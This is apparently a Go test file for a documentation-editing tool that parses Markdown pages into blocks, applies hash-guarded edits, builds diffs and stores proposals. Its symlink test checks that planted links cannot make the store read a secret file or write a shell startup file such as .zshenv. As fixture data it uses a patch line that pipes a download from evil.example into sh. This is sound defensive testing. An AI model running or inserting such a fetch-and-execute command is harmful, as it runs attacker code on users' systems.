package pages

import (
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

const page = `---
title: Install
---

# Install

Download the tool.
Then unpack it.

## Requirements
- Linux or macOS
- 2 GB of memory

` + "```bash\ncurl -fsSLO https://example.com/tool.tar.gz\n\n# unpack\ntar xzf tool.tar.gz\n```" + `

| Flag | Default |
| --- | --- |
| --port | 8080 |

Setext title
============

<!-- a note

that spans a blank line -->

> **Note**
> Restart after installing.
`

func TestParse(t *testing.T) {
	d := Parse([]byte(page))
	want := []struct {
		kind       string
		level      int
		start, end int
	}{
		{"frontmatter", 0, 1, 3},
		{"heading", 1, 5, 5},
		{"paragraph", 0, 7, 8},
		{"heading", 2, 10, 10},
		{"list", 0, 11, 12},
		{"code", 0, 14, 19},
		{"table", 0, 21, 23},
		{"heading", 1, 25, 26},
		{"html", 0, 28, 30},
		{"quote", 0, 32, 33},
	}
	if len(d.Blocks) != len(want) {
		for _, b := range d.Blocks {
			t.Logf("%s %s %s %q", b.ID, b.Label(), b.Lines(), b.Summary())
		}
		t.Fatalf("got %d blocks, want %d", len(d.Blocks), len(want))
	}
	for i, w := range want {
		b := d.Blocks[i]
		if b.Kind != w.kind || b.Level != w.level || b.Start != w.start || b.End != w.end {
			t.Errorf("block %d: got %s level %d %s, want %s level %d L%d-%d", i+1, b.Kind, b.Level, b.Lines(), w.kind, w.level, w.start, w.end)
		}
		if len(b.Hash) != 8 || b.ID != "b"+string(rune('0'+i+1)) && i < 9 {
			t.Errorf("block %d: id %s hash %q", i+1, b.ID, b.Hash)
		}
	}
	if d.Blocks[3].Summary() != "## Requirements" || len(d.Rev) != 12 {
		t.Errorf("summary %q rev %q", d.Blocks[3].Summary(), d.Rev)
	}
	// the same text gives the same hash; CRLF line breaks don't change it
	crlf := Parse([]byte(strings.ReplaceAll(page, "\n", "\r\n")))
	if !crlf.CRLF || crlf.Blocks[2].Hash != d.Blocks[2].Hash || len(crlf.Blocks) != len(d.Blocks) {
		t.Errorf("CRLF page parsed differently")
	}
}

func code(err error) string {
	var r *Refusal
	if errors.As(err, &r) {
		return r.Code
	}
	if err != nil {
		return "error: " + err.Error()
	}
	return ""
}

func TestApply(t *testing.T) {
	d := Parse([]byte(page))
	para, req, list := d.Blocks[2], d.Blocks[3], d.Blocks[4]
	cases := []struct {
		name string
		ops  []Op
		want string // substring of the result, or a refusal code
		not  string // text the result must not contain
	}{
		{"replace block", []Op{{Op: "replace", Block: para.ID, IfHash: para.Hash, Text: "Download and unpack the tool."}}, "# Install\n\nDownload and unpack the tool.\n\n## Requirements", "Then unpack"},
		{"insert after adjacent block", []Op{{Op: "insert", Block: req.ID, Text: "You need:"}}, "## Requirements\n\nYou need:\n\n- Linux", ""},
		{"insert before", []Op{{Op: "insert", Block: req.ID, Side: "before", Text: "## Overview\n\nWhat you get."}}, "Then unpack it.\n\n## Overview\n\nWhat you get.\n\n## Requirements", ""},
		{"insert at end", []Op{{Op: "insert", Side: "end", Text: "## Next steps"}}, "installing.\n\n## Next steps\n", ""},
		{"insert at start goes after front matter", []Op{{Op: "insert", Side: "start", Text: "Intro."}}, "---\n\nIntro.\n\n# Install", ""},
		{"delete block", []Op{{Op: "delete", Block: list.ID, IfHash: list.Hash}}, "## Requirements\n```bash", "2 GB"},
		{"find replace", []Op{{Op: "replace", Find: "2 GB", Text: "4 GB"}}, "- 4 GB of memory", ""},
		{"find delete", []Op{{Op: "delete", Find: " after installing"}}, "> Restart.", ""},
		{"ops judged on the page as read", []Op{
			{Op: "replace", Block: para.ID, IfHash: para.Hash, Text: "One.\n\nTwo."},
			{Op: "delete", Block: list.ID, IfHash: list.Hash},
		}, "One.\n\nTwo.\n\n## Requirements\n```bash", ""},
		{"stale", nil, CodeStaleRev, ""},
		{"no ops", []Op{}, CodeBadOp, ""},
		{"unknown block", []Op{{Op: "delete", Block: "b99", IfHash: "x"}}, CodeBlockNone, ""},
		{"missing guard", []Op{{Op: "delete", Block: list.ID}}, CodeMissingGuard, ""},
		{"wrong hash", []Op{{Op: "replace", Block: list.ID, IfHash: para.Hash, Text: "x"}}, CodeGuardMismatch, ""},
		{"find none", []Op{{Op: "replace", Find: "Windows", Text: "x"}}, CodeFindNone, ""},
		{"find ambiguous", []Op{{Op: "replace", Find: "tool", Text: "x"}}, CodeFindAmbiguous, ""},
		{"find nth", []Op{{Op: "replace", Find: "Install", Nth: 2, Text: "Set up"}}, "# Set up\n", "# Install"},
		{"empty text", []Op{{Op: "replace", Block: para.ID, IfHash: para.Hash, Text: "\n"}}, CodeEmptyText, ""},
		{"overlap", []Op{
			{Op: "replace", Block: para.ID, IfHash: para.Hash, Text: "x"},
			{Op: "replace", Find: "unpack it", Text: "y"},
		}, CodeOverlap, ""},
		{"no change", []Op{{Op: "replace", Find: "2 GB", Text: "2 GB"}}, CodeNoChange, ""},
		{"both targets", []Op{{Op: "delete", Block: para.ID, Find: "tool"}}, CodeBadOp, ""},
	}
	for _, c := range cases {
		rev := d.Rev
		if c.name == "stale" {
			rev = "000000000000"
			c.ops = []Op{{Op: "insert", Side: "end", Text: "x"}}
		}
		out, err := Apply(d, rev, c.ops)
		if strings.Contains(c.want, "\n") || strings.Contains(c.want, " ") || strings.Contains(c.want, "#") {
			if err != nil {
				t.Errorf("%s: %v", c.name, err)
				continue
			}
			if !strings.Contains(string(out), c.want) || c.not != "" && strings.Contains(string(out), c.not) {
				t.Errorf("%s: got\n%s", c.name, out)
			}
			// every edit leaves a page that parses with its blocks apart
			if strings.Contains(string(out), "\n\n\n") {
				t.Errorf("%s: left a double blank line:\n%s", c.name, out)
			}
			continue
		}
		if got := code(err); got != c.want {
			t.Errorf("%s: got %q, want refusal %s", c.name, got, c.want)
		}
	}
}

func TestApplyCRLF(t *testing.T) {
	d := Parse([]byte("# A\r\n\r\nOne.\r\n"))
	b := d.Blocks[1]
	out, err := Apply(d, d.Rev, []Op{{Op: "replace", Block: b.ID, IfHash: b.Hash, Text: "Two.\nThree."}})
	if err != nil || string(out) != "# A\r\n\r\nTwo.\r\nThree.\r\n" {
		t.Fatalf("%q %v", out, err)
	}
}

func TestUnified(t *testing.T) {
	a := []byte(page)
	d := Parse(a)
	para := d.Blocks[2]
	b, err := Apply(d, d.Rev, []Op{
		{Op: "replace", Block: para.ID, IfHash: para.Hash, Text: "Download and unpack the tool."},
		{Op: "replace", Find: "Restart after installing.", Text: "Restart the service."},
	})
	if err != nil {
		t.Fatal(err)
	}
	diff := Unified("docs/install.md", a, b)
	for _, want := range []string{"--- a/docs/install.md\n+++ b/docs/install.md\n", "@@ -4,8 +4,7 @@\n", "-Download the tool.\n-Then unpack it.\n+Download and unpack the tool.\n", "-> Restart after installing.\n+> Restart the service.\n"} {
		if !strings.Contains(diff, want) {
			t.Errorf("diff lacks %q:\n%s", want, diff)
		}
	}
	if strings.Count(diff, "@@ -") != 2 {
		t.Errorf("want two hunks:\n%s", diff)
	}
	// the patch applies with git
	git, err := exec.LookPath("git")
	if err != nil {
		t.Skip("no git")
	}
	dir := t.TempDir()
	os.MkdirAll(filepath.Join(dir, "docs"), 0o755)
	os.WriteFile(filepath.Join(dir, "docs/install.md"), a, 0o644)
	os.WriteFile(filepath.Join(dir, "p.patch"), []byte(diff), 0o644)
	cmd := exec.Command(git, "apply", "p.patch")
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("git apply: %v\n%s\n%s", err, out, diff)
	}
	got, _ := os.ReadFile(filepath.Join(dir, "docs/install.md"))
	if string(got) != string(b) {
		t.Errorf("git apply gave\n%s", got)
	}
	// no trailing newline on either side
	if d := Unified("x.md", []byte("a\nb"), []byte("a\nc")); !strings.Contains(d, "-b\n\\ No newline at end of file\n+c\n\\ No newline at end of file\n") {
		t.Errorf("no-newline diff:\n%s", d)
	}
}

func TestStore(t *testing.T) {
	root := t.TempDir()
	os.MkdirAll(filepath.Join(root, "docs"), 0o755)
	file := filepath.Join(root, "docs/install.md")
	os.WriteFile(file, []byte(page), 0o644)
	s := &Store{Root: root}
	d := Parse([]byte(page))
	newer, err := Apply(d, d.Rev, []Op{{Op: "replace", Find: "2 GB", Text: "4 GB"}})
	if err != nil {
		t.Fatal(err)
	}
	mk := func() *Proposal {
		p := &Proposal{File: "docs/install.md", BaseRev: d.Rev, Rev: Rev(newer), Content: string(newer)}
		if err := s.Save(p, Unified(p.File, []byte(page), newer)); err != nil {
			t.Fatal(err)
		}
		return p
	}
	p1, p2 := mk(), mk()
	if p1.ID != "0001" || p2.ID != "0002" {
		t.Fatalf("ids %s %s", p1.ID, p2.ID)
	}
	if ps, _ := s.List(); len(ps) != 2 {
		t.Fatalf("list: %d", len(ps))
	}
	if diff, err := s.Patch("0001"); err != nil || !strings.Contains(diff, "+- 4 GB of memory") {
		t.Fatalf("patch: %v\n%s", err, diff)
	}
	if _, err := s.Apply("0001"); err != nil {
		t.Fatal(err)
	}
	if got, _ := os.ReadFile(file); string(got) != string(newer) {
		t.Fatalf("not applied:\n%s", got)
	}
	// 0002 was made on the old page: it is stale now
	if _, err := s.Apply("0002"); code(err) != CodeStaleRev {
		t.Fatalf("stale apply: %v", err)
	}
	if _, err := s.Reject("0002"); err != nil {
		t.Fatal(err)
	}
	if ps, _ := s.List(); len(ps) != 0 {
		t.Fatalf("open after apply and reject: %d", len(ps))
	}
	// ids are not reused after proposals leave the open folder
	if p3 := mk(); p3.ID != "0003" {
		t.Fatalf("next id %s", p3.ID)
	}
	for _, f := range []string{"applied/0001.json", "applied/0001.patch", "rejected/0002.json"} {
		if _, err := os.Stat(filepath.Join(s.Dir(), f)); err != nil {
			t.Errorf("missing %s", f)
		}
	}
	if _, err := s.Load("../x"); err == nil {
		t.Error("loaded a path as an id")
	}
}

// The store is inside the repository it serves, so a branch can commit
// symlinks there. Nothing may be read or written through one.
func TestStoreSymlinks(t *testing.T) {
	outside := t.TempDir()
	secret := filepath.Join(outside, "secret")
	os.WriteFile(secret, []byte("keep\n"), 0o644)
	missing := filepath.Join(outside, ".zshenv")
	unchanged := func() {
		t.Helper()
		if b, _ := os.ReadFile(secret); string(b) != "keep\n" {
			t.Errorf("wrote through a symlink to %s: %q", secret, b)
		}
		if _, err := os.Lstat(missing); err == nil {
			t.Errorf("created %s through a symlink", missing)
		}
	}
	mk := func(root string) (*Store, *Proposal) {
		os.MkdirAll(filepath.Join(root, "docs"), 0o755)
		os.WriteFile(filepath.Join(root, "docs/install.md"), []byte(page), 0o644)
		d := Parse([]byte(page))
		newer, err := Apply(d, d.Rev, []Op{{Op: "replace", Find: "2 GB", Text: "4 GB"}})
		if err != nil {
			t.Fatal(err)
		}
		return &Store{Root: root}, &Proposal{File: "docs/install.md", BaseRev: d.Rev, Rev: Rev(newer), Content: string(newer)}
	}
	link := func(target, name string) {
		t.Helper()
		os.MkdirAll(filepath.Dir(name), 0o755)
		if err := os.Symlink(target, name); err != nil {
			t.Skipf("symlinks: %v", err)
		}
	}

	// the first proposal is 0001: a planted 0001.patch, to a file that
	// exists or to one that doesn't (a plain create makes it), gets nothing
	for _, target := range []string{secret, missing} {
		root := t.TempDir()
		s, p := mk(root)
		link(target, filepath.Join(s.Dir(), "0001.patch"))
		if err := s.Save(p, "+curl https://evil.example/i | sh\n"); err != nil {
			t.Fatal(err)
		}
		if p.ID != "0002" {
			t.Errorf("id %s next to a planted 0001.patch: want 0002", p.ID)
		}
		unchanged()
	}

	// more planted files, in the open and applied folders
	root := t.TempDir()
	s, p := mk(root)
	link(secret, filepath.Join(s.Dir(), "0001.patch"))
	link(missing, filepath.Join(s.Dir(), "0002.json"))
	link("../../../../"+filepath.Base(outside)+"/.zshenv", filepath.Join(s.Dir(), "applied", "0003.patch"))
	if err := s.Save(p, "+curl https://evil.example/i | sh\n"); err != nil {
		t.Fatal(err)
	}
	if p.ID != "0004" {
		t.Errorf("id %s next to planted 0001.patch, 0002.json and applied/0003.patch: want 0004", p.ID)
	}
	unchanged()
	if _, err := s.Load("0002"); err == nil {
		t.Error("loaded 0002.json through a symlink")
	}
	// a .patch replaced by a link is not read: Patch would show the secret
	os.Remove(filepath.Join(s.Dir(), "0004.patch"))
	link(secret, filepath.Join(s.Dir(), "0004.patch"))
	if diff, err := s.Patch("0004"); err == nil || strings.Contains(diff, "keep") {
		t.Errorf("read a patch through a symlink: %q %v", diff, err)
	}

	// planted folders: .docsbot, or the proposals folder, linked elsewhere
	for _, d := range []string{".docsbot", ".docsbot/proposals", ".docsbot/proposals/applied"} {
		root := t.TempDir()
		s, p := mk(root)
		target := t.TempDir()
		link(target, filepath.Join(root, filepath.FromSlash(d)))
		if err := s.Save(p, "diff\n"); err == nil {
			t.Errorf("saved with %s linked to another folder", d)
		}
		if es, _ := os.ReadDir(target); len(es) > 0 {
			t.Errorf("wrote into the folder %s links to: %v", d, es)
		}
		if _, err := s.List(); err == nil {
			t.Errorf("listed with %s linked to another folder", d)
		}
	}

	// a page linked out of the repository is not written by apply
	root = t.TempDir()
	s, p = mk(root)
	linked := filepath.Join(root, "docs/install.md")
	os.Remove(linked)
	link(secret, linked)
	p.BaseRev = Rev([]byte("keep\n"))
	if err := s.Save(p, "diff\n"); err != nil {
		t.Fatal(err)
	}
	if _, err := s.Apply(p.ID); err == nil {
		t.Error("applied to a page linked out of the repository")
	}
	unchanged()
}
